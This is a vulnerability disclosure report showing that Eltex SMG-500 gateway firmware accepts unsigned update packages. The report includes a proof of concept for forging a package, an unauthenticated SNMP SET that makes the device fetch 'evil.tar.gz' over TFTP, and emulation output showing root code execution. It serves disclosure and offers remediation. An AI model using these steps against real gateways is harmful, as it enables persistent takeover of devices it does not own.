# Eltex SMG-500 — Firmware update packages are not signed: the only check is an unkeyed MD5 shipped inside the package

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 (Improper Verification of Cryptographic Signature); secondary CWE-798 (factory-default SNMP write community) |
| CVSS 3.1 | 8.8 `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Affected firmware | `smg500_firmware_3.20.5.4900.bin` (version 3.20.5, `BUILD=3.20.5.4900`) |
| SHA-256 | `db9f89a88e0eaff5d829f7ca2d2210371ad0722ad9dc426c160f7c15a5ac6038` |
| Vendor | Eltex |
| Firmware ID | B09-29 |
| Report date | 2026-12-29 |

## CVE Submission Summary
Eltex SMG-500 firmware 3.20.5.4900 accepts update packages verified only by an unkeyed MD5 hash shipped inside the package itself. An attacker can supply a tampered package with a recomputed `image.hash` and obtain persistent root code execution on a factory-default device, as confirmed by executing the unmodified vendor installer in full-system emulation.

- **Affected Product & Firmware:** Eltex SMG-500, firmware `3.20.5.4900` (`smg500_firmware_3.20.5.4900.bin`)
- **Vulnerability Type & CWE:** Missing firmware signature verification (`CWE-347`), with secondary `CWE-798` (default SNMP write community `private`) and `CWE-321`/`CWE-295` (cleartext or unvalidated-HTTPS update downloads)
- **Vulnerable Component / Function:** `/usr/local/scripts/test_firmware` (MD5 gate at L135–151, rejection at L279–282) and `upd_bootloader` (L33–35)
- **Attack Vector & Preconditions:** Adjacent-network attacker on a factory-default device via SNMP `smgUpdateFw` (default community `private`, TFTP fetch), or an on-path/rogue-DHCP position for enabled auto-update channels
- **Confirmed Impact:** Unmodified vendor `test_firmware` accepted a forged package (exit 0), wrote its kernel and persistent filesystems, and executed the attacker's `/tmp/fs/install` as root after reboot; the unmodified-hash control was rejected (`Bad Hash`, exit 3).

## Summary
Eltex SMG-500 (ARM64 SIP gateway) firmware 3.20.5.4900 installs update packages without any signature check.
The only gate in the installer `/usr/local/scripts/test_firmware` compares `image/image.hash` — a plain MD5 of the
package's own files that is distributed *inside* the same package — with an MD5 the device recomputes. An attacker who
can supply a package therefore recomputes `image.hash` and installs arbitrary kernel, initrd and application content;
the application installer inside the payload is then executed as root at every boot. According to the static analysis, a
package reaches the installer without credentials on a factory-default device through the SNMP object `smgUpdateFw`
(default write community `private`, file fetched over TFTP) and through the auto-update subsystem (cleartext
TFTP/FTP/HTTP, HTTPS with `--no-check-certificate`, steerable by DHCP options 66/67/43). In full-system QEMU the
unmodified vendor installer accepted a forged package ("Hash correct" … "Firmware installed", exit 0) and the
attacker's line ran as root after the reboot, while the same package with the vendor's `image.hash` was rejected
("Bad Hash", exit 3).

## Vulnerability Details

### 1. Root cause: an unkeyed MD5 that travels with the data is the only verification
`/usr/local/scripts/test_firmware` (initrd inside `image/smg500_initrd`; 300 lines; sha256 `d218ad16…8c76d91`):

- L135-143: `image/image.hash` must exist; it is moved out of `image/` (`mv $IMG_PATH/image.hash $FW_PATH/image.hash`).
- L145-151: `F1` = content of `image.hash`; `F2=\`cat * | md5sum\`` over the seven remaining files in glob order
  (`buildinfo smg500_devtree smg500_fs smg500_fs_upd smg500_initrd smg500_kernel version`); equal → "Hash correct".
- L279-282: otherwise "Bad Hash", `ERRCODE=3` (the MD5 gate is enforced; the problem is that nothing signed is checked).

Recomputed on the server for the vendor package: `cat buildinfo smg500_devtree smg500_fs smg500_fs_upd smg500_initrd
smg500_kernel version | md5sum` → `896debc23dc919d20c3cc4cb1752ae19  -`, identical to the shipped `image.hash`.
The expected value is thus supplied by whoever builds the package — it is a transport checksum, not an authorisation
check.

![image](image/1.png)

No signature or public-key check exists in the update path: a `grep` for `openssl|gpg|signature|verify|sha256|ucert`
over `usr/local/scripts`, `etc/init.d` and `sbin` of the initrd finds only the two MD5 comparisons (`test_firmware`
L147, `upd_bootloader` L33), `openssl rsa` in `rc.params` L49 (extracts the web server's TLS key) and MD5s in the
disk test scripts `sbin/testdd` and `sbin/testdisk`.

### 2. What an accepted package controls
| Written by `test_firmware` | Where | Lines |
|---|---|---|
| `smg500_kernel`, `smg500_devtree`, `smg500_initrd`, `buildinfo` (plain `cp`) | `/boot/image` (eMMC p1) | L173-255 |
| `tar -xzf smg500_fs -C /tmp` | `/tmp/fs` (eMMC p2, persistent) | L257-263 |
| `tar -xzf smg500_fs_upd -C /tmp` | `/tmp/fs_upd` (eMMC p3, persistent) | L265-271 |

`/etc/init.d/rc.params` L5-19 runs `/tmp/fs/install` as root at every boot (partitions per `rc.emmc` L53-56); `install`
copies `mgapp`, `webspp`, `networkd`, `snmpd`, … from the package into the running system. `check_firmware_version`
(L81-104) compares versions only when the package has **no** `smg500_initrd`, so there is no anti-rollback either.

![image](image/2.png)

The bootloader path uses the same scheme: `upd_bootloader` L33-35 (`cat $IMAGE_DIR/* | md5sum` vs package
`image.hash`) and then `/usr/bin/bootloader update flash-image.bin`, whose only checks are "Error! File is too big"
before writing to `/dev/mmcblk0boot0` ("OK! File has been written successfully").

### 3. Delivery paths (static evidence)
| # | Entry point | Authentication | Evidence in this firmware |
|---|---|---|---|
| 1 | SNMP SET `ELTEX-SMG::smgUpdateFw` (OID `1.3.6.1.4.1.35265.1.29.25`), value `"<file> <tftp-ip>"` | SNMPv1/v2c community, factory default `rwcommunity private` | `fs/snmpd` strings below; `etc/config/snmpd.conf` L4-5; `inittab` L52 `::respawn:/sbin/snmpd.sh start` |
| 2 | Auto-update (`fs/networkd`, `inittab` L43) | none (`authentication: no`); `enable: yes`, but `update_firmware: no` by default | `cfg.yaml` L3175-3190; handler at vaddr `0x422600` ("catch DHCP 66/67/43 options") goes on after two checks only: `enable` and the interface ID |
| 3 | Web upload (`/services/firmware`, `/jx/firmware` in `fs/webspp`) | web login (not analysed) | `fs/webspp` strings: `mkdir /tmp/firmware`, `/tmp/firmware/firmware.tar.gz`, `test_firmware backup`, `test_firmware` |
| 4 | CLI / USB `get_firmware usb\|tftp\|ftp\|http\|scp`, `get_bootloader` | CLI login | `usr/local/scripts/get_firmware` L25-27, L80 |

For auto-update, `cfg.yaml` defaults are `enable: yes` and `update_config_onboot: yes`, but `update_firmware: no` and `update_config: no`; the DHCP 66/67/43 handler (`0x422600`) is gated only by `AutoUpdate` `enable` and the interface ID. The HTTPS firmware-download string in `fs/networkd` is at file offset `0x36f58`.

![image](image/3.png)

## Proof of Concept
Scripts are in `poc/`. They were written for the server lab and must only be used on equipment you own.

1. Forge the package on the host (`poc/forge.py <firmware.bin> <outdir>`): take the vendor `image/`, append a marker to
   `buildinfo`, add one line to `fs/install` inside `smg500_fs` (`echo "uid=$(id -u) origin=attacker-fs-install" >
   /tmp/disk/ATTACKER_MARKER`), tar it as `image/*`, and write `image.hash` in two variants:
   `fw_orighash.tar.gz` (vendor value kept — control) and `fw_rehash.tar.gz` (`md5` of the sorted concatenation).
2. Deliver it to the device (network delivery step; device-side installation is verified in `## Emulation Verification`). Factory-default device, no credentials:
   host `fw_rehash.tar.gz` as `evil.tar.gz` on a TFTP server and send
   `python3 poc/snmp_set_updatefw.py <device-ip> 'evil.tar.gz <tftp-server-ip>'` (default community `private`).
   `fs/snmpd` holds the command set `rm -Rf /tmp/firmware`, `/tmp/firmware/fw_copy_XXXXXX`, `tftp -g -r %s -l %s %s`,
   `/usr/local/scripts/test_firmware`, `reboot -f`. Alternatives: web upload, or a man-in-the-middle / rogue DHCP
   position on the auto-update channels.
3. Full-system emulation of the device side of step 2 (`poc/emu/`), which **was** executed:
   ```sh
   python3 poc/forge.py smg500_firmware_3.20.5.4900.bin _work/pkgs
   bash    poc/emu/build_lab.sh smg500_firmware_3.20.5.4900.bin _work/lab _work/pkgs poc/emu   # eMMC stand-in, initrds
   python3 poc/emu/run_poc.py _work/lab _work/run1        # boot 1: run test_firmware on both packages; boot 2: inspect
   ```

## Impact
An attacker in any of the positions above replaces the kernel, the initrd (the whole root filesystem) and every
application daemon of the gateway, or bricks it; bootloader packages go through the same MD5-only check, so the boot
area can be rewritten as well. The forged content runs as root at every boot and is indistinguishable from a vendor
update to the device. On a factory-default device a single unauthenticated SNMP SET from the LAN is enough; no user
interaction is needed.

| Attacker model | Vector | Score | Evidence |
|---|---|---|---|
| LAN attacker, SNMP default community, own TFTP server | `AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` | 8.8 | installer verified in full-system emulation; delivery path from static analysis |
| On-path attacker on the auto-update channels / rogue DHCP | `AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` | 7.6 | static analysis of update client and configuration |
| Authenticated web administrator (upload) | `AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` | 7.2 | static analysis of web upload handler |

## Suggested Remediation
1. Sign every update package (and the bootloader package) with a vendor key whose public part is stored on the device,
   and verify the signature in `test_firmware` / `upd_bootloader` before anything is copied to `/boot/image`, `/tmp/fs`,
   `/tmp/fs_upd` or the boot area; treat the MD5 as a checksum only.
2. Fetch updates only over authenticated, certificate-validated channels: remove `--no-check-certificate`, replace
   TFTP/FTP, and do not let DHCP options 66/67/43 select the update source without a signature check.
3. Remove the default SNMP write community (`private`) / require per-device credentials or SNMPv3 for `smgUpdateFw`,
   and add an anti-rollback (minimum version) check that cannot be skipped by including an initrd.

## Emulation Verification
**Environment: full-system QEMU (aarch64).** `qemu-system-aarch64` 10.2.1, `virt`, Cortex-A72 (TCG), 1 GB, running the
vendor kernel `smg500_kernel` (Linux 4.4.52) and the vendor initrd (`smg500_initrd` without its 64-byte U-Boot
header; ext2). The eMMC is represented by four 512 MiB ext4 partitions on virtio-blk (`vda1-4` → `/dev/mmcblk0p1-4`), matching
`/etc/init.d/rc.emmc`. To run the test inside the guest, the board-specific kernel modules `device_init_module` and
`pcmex_init_module` were blacklisted on the kernel command line, a `/verify-init` helper in the initrd ran the PoC in the
background before `exec`ing the unmodified `/sbin/init`, and the packages were staged on the data partition
(`/tmp/disk/poc`) instead of downloaded over TFTP. The exact QEMU command line is saved in `emulation_evidence/poc-run/boot*/qemu.cmd`.

Reproduce with the shipped PoC scripts:
```sh
python3 poc/forge.py smg500_firmware_3.20.5.4900.bin _work/pkgs
bash    poc/emu/build_lab.sh smg500_firmware_3.20.5.4900.bin _work/lab _work/pkgs poc/emu
python3 poc/emu/run_poc.py _work/lab _work/run1
```

Observed on the guest console (logs in `emulation_evidence/poc-run/`): the unmodified vendor script (`md5 f7eff796…`)
rejects the tampered package that still carries the vendor hash and accepts the same payload once
`image.hash` is recomputed; kernel, initrd, devtree and the marked `buildinfo` land in `/boot/image`, and the modified
installer lands in `/tmp/fs`:

```text
@@ === case 1 (control): tampered package, vendor image.hash kept ===
Bad Hash
@@ case 1 exit code: 3
@@ === case 2 (attack): same tampered package, image.hash recomputed by the attacker ===
Hash correct
Check firmware version...
Save Kernel. Please wait...      (DevTree, Ramdisk, Filesystem, Filesystem-upd follow)
Firmware installed
Please reboot
@@ case 2 exit code: 0
```

![image](image/4_emulation.png)

The guest then executed `reboot -f` (matching the vendor callers after an accepted update; `snmpd` runs `reboot -f`)
and was booted again from the same disk overlay. The vendor boot ran the attacker-modified `/tmp/fs/install` through
`rc.params`; the marker was written as root and the vendor web server came up on the updated device:

![image](image/5_emulation.png)

| Static claim | Dynamic result |
|---|---|
| `image.hash` is an unkeyed MD5 of the package members | control variant: "Bad Hash", exit 3; recomputed variant: "Hash correct" |
| An accepted package is written to `/boot/image`, `/tmp/fs`, `/tmp/fs_upd` | files present with the expected MD5s (kernel/initrd/devtree byte-identical to the vendor's, `buildinfo` carries the marker) |
| Payload code runs as root at every boot (`rc.params` → `install`) | boot 2: `ATTACKER_MARKER content: uid=0 origin=attacker-fs-install` |
| Updated system still runs the vendor userland and web service | vendor `webspp` answered `GET /` with `302` to `/login` and `GET /login` with `200` (4,053 bytes), and listened on ports 80/443 after reboot |

## References
- Firmware URL: https://data.nag.wiki/Eltex/IP-%D1%88%D0%BB%D1%8E%D0%B7%D1%8B/SMG-500/%D0%9F%D0%9E/smg500_firmware_3.20.5.4900.bin
- Firmware ID: B09-29
- Same installer design in the Eltex SMG-1016M firmware: report `Eltex/SMG-1016M__B02-21`
- Device-side files cited: `usr/local/scripts/test_firmware`, `usr/local/scripts/get_firmware`,
  `usr/local/scripts/upd_bootloader`, `usr/bin/bootloader`, `etc/init.d/rc.emmc`, `etc/init.d/rc.params`,
  `etc/inittab`, `sbin/snmpd.sh`, `etc/config/snmpd.conf`, `etc/config/cfg.yaml`, `fs/snmpd`, `fs/networkd`,
  `fs/webspp`, `fs/install`
